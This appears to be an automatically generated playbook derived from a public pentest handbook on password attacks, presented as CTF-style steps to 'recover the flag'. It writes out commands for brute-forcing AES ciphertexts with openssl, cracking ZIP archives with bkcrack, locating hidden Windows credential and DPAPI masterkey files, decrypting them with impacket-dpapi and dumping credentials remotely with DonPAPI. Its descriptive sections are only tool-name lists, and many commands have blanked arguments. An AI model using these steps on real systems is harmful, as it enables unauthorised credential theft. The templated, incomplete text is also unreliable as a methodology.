# Password Attacks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0B6CBA7772FEA670`
> Repository: 0xsyr0/Awesome-Cybersecurity-Handbooks
> Original path: handbooks/05_password_attacks.md
> Source: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/05_password_attacks.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

AES bkcrack Data Protection API (DPAPI) DonPAPI fcrack Group Policy Preferences (GPP) Hash-Buster hashcat Hydra John the Ripper Kerbrute LaZagne LUKS Medusa mimikatz MultiDump Patator PDFCrack psk-crack pypykatz RsaCtfTool Spray-Passwords SprayingToolkit VNC Password Recovery

## Concept

AES bkcrack Data Protection API (DPAPI) DonPAPI fcrack Group Policy Preferences (GPP) Hash-Buster hashcat Hydra John the Ripper Kerbrute LaZagne LUKS Medusa mimikatz MultiDump Patator PDFCrack psk-crack pypykatz RsaCtfTool Spray-Passwords SprayingToolkit VNC Password Recovery

## Objective

Reproduce the documented solution for Password Attacks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Create AES File
- Create String File
- For Loop
- Cracking .zip File

## Tools

python, file, hashcat, john, hydra, openssl, radare2, docker, crackmapexec, impacket, evil-winrm

## Phases

### analysis: Create AES File

Perform the documented Create AES File step.

```bash
aes-256-ctr
aes-128-ofb
aes-192-ofb
aes-256-ofb
aes-128-ecb
aes-192-ecb
aes-256-ecb
```

### analysis: Create String File

Perform the documented Create String File step.

```bash
Tq+CWzQS0wYzs2rJ+GNrPLP6qekDbwze6fIeRRwBK2WXHOhba7WR2OGNUFKoAvyW7njTCMlQzlwIRdJvaP2iYQ==
```

### analysis: For Loop

Perform the documented For Loop step.

**Expected:** $ for i in `cat aes`; do cat string | openssl enc -d -$i -K 214125442A472D4B6150645367566B59 -iv 0 -nopad -nosalt -base64; done

### analysis: Cracking .zip File

Perform the documented Cracking .zip File step.

```bash
./bkcrack -L .zip
```

### analysis: Cracking .zip File (command 2)

Perform the documented Cracking .zip File step.

```bash
cat plaintext.txt
Secret:<REDACTED_SECRET>
```

### analysis: Cracking .zip File (command 3)

Perform the documented Cracking .zip File step.

```bash
./bkcrack -c tmp/fd734d942c6f729a36606b16a3ef17f8/.txt -C .zip -p plaintext.txt
```

### analysis: List Vault

Perform the documented List Vault step.

```bash
C:\> vaultcmd /listcreds:"Windows Credentials" /all
```

**Expected:** mimikatz vault::list

### analysis: Credential Files

Perform the documented Credential Files step.

```bash
C:\> dir /a:h C:\Users\\AppData\Local\Microsoft\Credentials\
C:\> dir /a:h C:\Users\\AppData\Roaming\Microsoft\Credentials\
PS C:\> Get-ChildItem -Hidden C:\Users\\AppData\Local\Microsoft\Credentials\
PS C:\> Get-ChildItem -Hidden C:\Users\\AppData\Roaming\Microsoft\Credentials\
```

### analysis: Credential Files (command 2)

Perform the documented Credential Files step.

```bash
PS C:\> Get-ChildItem C:\Users\\AppData\Roaming\Microsoft\Protect\
PS C:\> Get-ChildItem C:\Users\\AppData\Local\Microsoft\Protect
PS C:\> Get-ChildItem -Hidden C:\Users\\AppData\Roaming\Microsoft\Protect\
PS C:\> Get-ChildItem -Hidden C:\Users\\AppData\Local\Microsoft\Protect\
PS C:\> Get-ChildItem -Hidden C:\Users\\AppData\Roaming\Microsoft\Protect\{SID}
PS C:\> Get-ChildItem -Hidden C:\Users\\AppData\Local\Microsoft\Protect\{SID}
```

### analysis: Get Masterkey

Perform the documented Get Masterkey step.

```bash
impacket-dpapi masterkey -file 99cf31a4-a552-4cf7-a8d7-aca2d6f7339b -password  -sid S-1-5-21-4024337825-2033395866-2055507597-1115
```

### exploitation: Decrypt Data

Perform the documented Decrypt Data step.

```bash
impacket-dpapi credential -file C4BB96844A5C9DD43D5B6A9759252BA6 -key 0xf8901b3125dd10208da9f66562df2e68e89a48cd0278b48a47f510df01418e68b253c61707f3935662243d81c0d352f1bc8055523bf65b2d763191ecd44e525a
```

### analysis: DonPAPI

https://github.com/login-securite/DonPAPI

```bash
DonPAPI /:@
DonPAPI -local_auth @
DonPAPI --hashes : /@
DonPAPI -laps /:@
```

## Source

- Repository: `0xsyr0/Awesome-Cybersecurity-Handbooks`
- Path: `handbooks/05_password_attacks.md`
- Commit: `c5672bdd871a4f128abb237eaf677770874d5651`
- URL: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/05_password_attacks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
